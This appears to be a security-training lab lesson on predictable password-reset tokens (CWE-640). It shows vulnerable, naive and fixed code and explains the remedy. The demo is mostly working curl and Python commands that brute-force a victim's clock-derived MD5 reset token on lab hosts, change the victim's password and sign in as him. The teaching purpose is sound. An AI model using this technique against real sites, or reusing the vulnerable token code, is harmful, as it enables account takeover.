---
id: predictable-reset-token
category: A07
vulnerability: Predictable password reset token
title: A reset link built from the clock
target: portal
entry: reset
modes: vulnerable, naive, fixed
order: 90
cwe: CWE-640
severity: 5
severity_reason: Builds a valid reset link and takes over any customer's account
guide-1-field: customer
guide-1-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html
source: portal/src/variants/predictable-reset-token
---

## What

"Forgot your password?" on the customer portal now emails a link. Whoever opens it may choose a new
password, no questions asked, so the token in that link is as good as the password itself. It only
works if nobody can guess it.

This portal builds the token from the customer's name and the clock. Anna is the attacker here: she
resets her own account, reads her own email, recognises how the token is made, and then asks for a
reset of Erik's account. She never sees Erik's email; she works out his token from the time the
portal answered her.

## Demo

**1. Vulnerable.** In the Victim pane, ask for a reset link as Anna:

```victim
anna.berg
```

"If that customer exists, we have emailed a link." Now the same from the attacker box, where Anna
can read her mail. Sign in to her Fjordpost mailbox:

```attacker-terminal
curl -s -c ~/mail-vulnerable.jar -o /dev/null -X POST http://mail:8025/login -d address=anna.berg@nordvik.example -d secret=anna-mail-demo-only
```

Ask for a reset of her own account and keep the server's `Date` header, the second it answered:

```attacker-terminal
d=$(curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/vulnerable/reset -d customer=anna.berg | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'); echo "$d"
```

Read the token from the link in her mail:

```attacker-terminal
t=$(curl -s -b ~/mail-vulnerable.jar http://mail:8025/ | grep -o 'vulnerable/reset/choose?token=[0-9a-f]*' | head -1 | cut -d= -f2); echo "$t"
```

32 hex characters: the length of an MD5. Try the obvious guess, MD5 of her name and the seconds
around the `Date`:

```attacker-terminal
python3 -c 'import hashlib,sys,email.utils as e; s=int(e.parsedate_to_datetime(sys.argv[1]).timestamp()); print([f"anna.berg:{x}" for x in range(s-2,s+3) if hashlib.md5(f"anna.berg:{x}".encode()).hexdigest()==sys.argv[2]])' "$d" "$t"
```

`['anna.berg:…']`: the token is `md5("anna.berg:<unix seconds>")`. Now ask for Erik's reset, and try
the five seconds around the server's answer against the link page:

```attacker-terminal
tok=; d=$(curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/vulnerable/reset -d customer=erik.lund | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'); s=$(python3 -c 'import sys,email.utils as e; print(int(e.parsedate_to_datetime(sys.argv[1]).timestamp()))' "$d"); for x in $(seq $((s-2)) $((s+2))); do k=$(printf 'erik.lund:%s' "$x" | md5sum | cut -d' ' -f1); curl -s "http://portal:3000/v/predictable-reset-token/vulnerable/reset/choose?token=$k" | grep -q 'Choose a new password' && tok=$k && break; done; echo "$tok"
```

One of five candidates opens "Choose a new password": Erik's link, which only Erik was sent. Choose
his new password:

```attacker-terminal
curl -s -X POST http://portal:3000/v/predictable-reset-token/vulnerable/reset/choose -d token=$tok -d secret=taken-over-7 | grep -o 'Your password has been changed\.'
```

and sign in as him:

```attacker-terminal
curl -s -c ~/erik-vulnerable.jar -b ~/erik-vulnerable.jar -L http://portal:3000/v/predictable-reset-token/vulnerable/login -d customer=erik.lund -d secret=taken-over-7 | grep -o 'Welcome back, [^<]*'
```

`Welcome back, erik.lund`. His old password no longer works, and every session he had was ended.

**2. Naive fix.** Reset the customer portal first (Erik gets his password back, and the mailboxes are
emptied), then switch to *Naive fix* (press `2`). The developer moved to milliseconds: a thousand
candidates in every second. Sign in to Anna's mailbox again:

```attacker-terminal
curl -s -c ~/mail-naive.jar -o /dev/null -X POST http://mail:8025/login -d address=anna.berg@nordvik.example -d secret=anna-mail-demo-only
```

The five-second guess finds nothing now:

```attacker-terminal
tok=; d=$(curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/naive/reset -d customer=erik.lund | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'); s=$(python3 -c 'import sys,email.utils as e; print(int(e.parsedate_to_datetime(sys.argv[1]).timestamp()))' "$d"); for x in $(seq $((s-2)) $((s+2))); do k=$(printf 'erik.lund:%s' "$x" | md5sum | cut -d' ' -f1); curl -s "http://portal:3000/v/predictable-reset-token/naive/reset/choose?token=$k" | grep -q 'Choose a new password' && tok=$k && break; done; echo "$tok"
```

So Anna sandwiches Erik's request between two of her own, as fast as the shell can send them:

```attacker-terminal
for u in anna.berg erik.lund anna.berg; do curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/naive/reset -d customer=$u | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'; done > ~/dates-naive.txt; cat ~/dates-naive.txt
```

Her two newest links, newest first:

```attacker-terminal
curl -s -b ~/mail-naive.jar http://mail:8025/ | grep -o 'naive/reset/choose?token=[0-9a-f]*' | uniq | head -2 | cut -d= -f2 > ~/anna-tokens-naive.txt; cat ~/anna-tokens-naive.txt
```

Each of her tokens is `md5("anna.berg:<milliseconds>")` within a second of its `Date`, so she finds
both milliseconds offline, and Erik's lies strictly between them. The candidates:

```attacker-terminal
python3 -c 'import hashlib,sys,email.utils as e; d=open(sys.argv[1]).read().splitlines(); t=open(sys.argv[2]).read().split(); s=lambda x: int(e.parsedate_to_datetime(x).timestamp())*1000; f=lambda x,k: next((m for m in range(s(x)-1000,s(x)+2000) if hashlib.md5(f"anna.berg:{m}".encode()).hexdigest()==k),None); a=f(d[0],t[1]); b=f(d[2],t[0]); r=range(a+1,b) if None not in (a,b) and b-a<=300 else []; [print(m) for m in r]' ~/dates-naive.txt ~/anna-tokens-naive.txt > ~/ms-naive.txt; wc -l < ~/ms-naive.txt
```

A few dozen milliseconds. Try each against the link page:

```attacker-terminal
tok=; for x in $(cat ~/ms-naive.txt); do k=$(printf 'erik.lund:%s' "$x" | md5sum | cut -d' ' -f1); curl -s "http://portal:3000/v/predictable-reset-token/naive/reset/choose?token=$k" | grep -q 'Choose a new password' && tok=$k && break; done; echo "$tok"
```

Erik's token again. The rest is the same as before:

```attacker-terminal
curl -s -X POST http://portal:3000/v/predictable-reset-token/naive/reset/choose -d token=$tok -d secret=taken-over-7 | grep -o 'Your password has been changed\.'
```

```attacker-terminal
curl -s -c ~/erik-naive.jar -b ~/erik-naive.jar -L http://portal:3000/v/predictable-reset-token/naive/login -d customer=erik.lund -d secret=taken-over-7 | grep -o 'Welcome back, [^<]*'
```

`Welcome back, erik.lund`. More digits of the clock made the search bigger, not impossible: the
attacker controls when the requests around the victim's happen.

**3. Fixed.** Reset the customer portal first, then switch to *Fixed* (press `3`). Sign in to Anna's
mailbox:

```attacker-terminal
curl -s -c ~/mail-fixed.jar -o /dev/null -X POST http://mail:8025/login -d address=anna.berg@nordvik.example -d secret=anna-mail-demo-only
```

The five seconds:

```attacker-terminal
tok=; d=$(curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/fixed/reset -d customer=erik.lund | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'); s=$(python3 -c 'import sys,email.utils as e; print(int(e.parsedate_to_datetime(sys.argv[1]).timestamp()))' "$d"); for x in $(seq $((s-2)) $((s+2))); do k=$(printf 'erik.lund:%s' "$x" | md5sum | cut -d' ' -f1); curl -s "http://portal:3000/v/predictable-reset-token/fixed/reset/choose?token=$k" | grep -q 'Choose a new password' && tok=$k && break; done; echo "$tok"
```

Nothing. The sandwich:

```attacker-terminal
for u in anna.berg erik.lund anna.berg; do curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/fixed/reset -d customer=$u | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'; done > ~/dates-fixed.txt; cat ~/dates-fixed.txt
```

```attacker-terminal
curl -s -b ~/mail-fixed.jar http://mail:8025/ | grep -o 'fixed/reset/choose?token=[0-9a-f]*' | uniq | head -2 | cut -d= -f2 > ~/anna-tokens-fixed.txt; cat ~/anna-tokens-fixed.txt
```

64 hex characters now, and no clock in them:

```attacker-terminal
python3 -c 'import hashlib,sys,email.utils as e; d=open(sys.argv[1]).read().splitlines(); t=open(sys.argv[2]).read().split(); s=lambda x: int(e.parsedate_to_datetime(x).timestamp())*1000; f=lambda x,k: next((m for m in range(s(x)-1000,s(x)+2000) if hashlib.md5(f"anna.berg:{m}".encode()).hexdigest()==k),None); a=f(d[0],t[1]); b=f(d[2],t[0]); r=range(a+1,b) if None not in (a,b) and b-a<=300 else []; [print(m) for m in r]' ~/dates-fixed.txt ~/anna-tokens-fixed.txt > ~/ms-fixed.txt; wc -l < ~/ms-fixed.txt
```

`0`: no millisecond makes her tokens, so there is nothing to put between them.

```attacker-terminal
tok=; for x in $(cat ~/ms-fixed.txt); do k=$(printf 'erik.lund:%s' "$x" | md5sum | cut -d' ' -f1); curl -s "http://portal:3000/v/predictable-reset-token/fixed/reset/choose?token=$k" | grep -q 'Choose a new password' && tok=$k && break; done; echo "$tok"
```

```attacker-terminal
curl -s -X POST http://portal:3000/v/predictable-reset-token/fixed/reset/choose -d token=$tok -d secret=taken-over-7 | grep -o 'Your password has been changed\.'
```

```attacker-terminal
curl -s -c ~/erik-fixed.jar -b ~/erik-fixed.jar -L http://portal:3000/v/predictable-reset-token/fixed/login -d customer=erik.lund -d secret=taken-over-7 | grep -o 'Welcome back, [^<]*'
```

No token, no change, no sign-in: Erik's password is still his own.

## Why

`vulnerable.ts` makes the token from things the attacker knows:

```ts
issue: (u) => createHash("md5").update(`${u}:${Math.floor(Date.now() / 1000)}`).digest("hex"),
```

- The username is public, and the time is in the server's own `Date` header, to the second. MD5 is
  not a secret either: it is a fixed function anyone can run. A hash of guessable inputs is exactly
  as guessable as the inputs, here five values.
- Anna does not need to break anything. Her own reset email shows her the shape (32 hex characters),
  and one guess at the recipe confirms it.

The naive fix adds precision:

```ts
issue: (u) => createHash("md5").update(`${u}:${Date.now()}`).digest("hex"),
```

- A thousand values per second instead of one, but the attacker chooses when to look. Two requests
  of her own, just before and just after the victim's, pin the victim's millisecond to the gap between
  them, which she can measure exactly because her own tokens give their milliseconds away.
- The token is also stored as it is, so anyone who can read `reset_tokens` (a backup, a SQL injection)
  can use every live link.

## Fix

`fixed.ts` takes the token from the operating system's random number generator and keeps only its
hash:

```ts
issue: () => randomBytes(32).toString("hex"),
store: sha256,
find: sha256,
```

- **Random, not derived.** 32 bytes from a cryptographically secure generator (`randomBytes`,
  `secrets.token_urlsafe(32)` in Python, `SecureRandom` in Java): 256 bits that no clock, name or
  counter predicts. `Math.random()`, a UUIDv1 (a timestamp and a MAC address) or a hash of the time
  make the same mistake as the code above; only the search gets bigger.
- **Store a hash.** The link carries the token, the database only its SHA-256, so a leaked table
  holds no usable links. The lookup goes by that hash, so how long a lookup takes tells an attacker
  nothing about the token itself.
- **Single use, short life.** A link works once (`used_at` is set in the same statement that checks
  it) and for 15 minutes. A used, expired or made-up token gets the same "This link is not valid or
  has expired." page, and the reset form gives the same answer whether or not the customer exists.
- **After the change,** every other link of the customer is used up too, every session of the
  customer is ended, and the link page sends no `Referer` (`Referrer-Policy: no-referrer`), so the
  token in its address doesn't leak to anything it loads.
- **Limit the requests.** Every mode allows at most three live links per customer in 15 minutes
  (counted in the `INSERT` itself, with the same answer past the cap), so nobody can fill a mailbox
  or ask for links in bulk. That doesn't stop the sandwich, which needs only two links of Anna's and
  one of Erik's; a real app also limits requests per source. If you run a part again, reset the
  customer portal first, or the cap swallows the new links.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A reset token is a password for the account: it has to be as unguessable as a strong one.
- Anything built from the time, the username or a counter can be searched, however it is hashed;
  the attacker's own tokens and the server's `Date` header narrow the search.
- Use 32 random bytes from a secure generator, store only a hash, use it once (and end the customer's other links with it), let it expire, and
  limit how often an account can ask.
- Weakness: [CWE-640: Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html),
  with [CWE-330: Use of Insufficiently Random Values](https://cwe.mitre.org/data/definitions/330.html).
- Further reading: the [OWASP Forgot Password Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html),
  "URL Tokens".
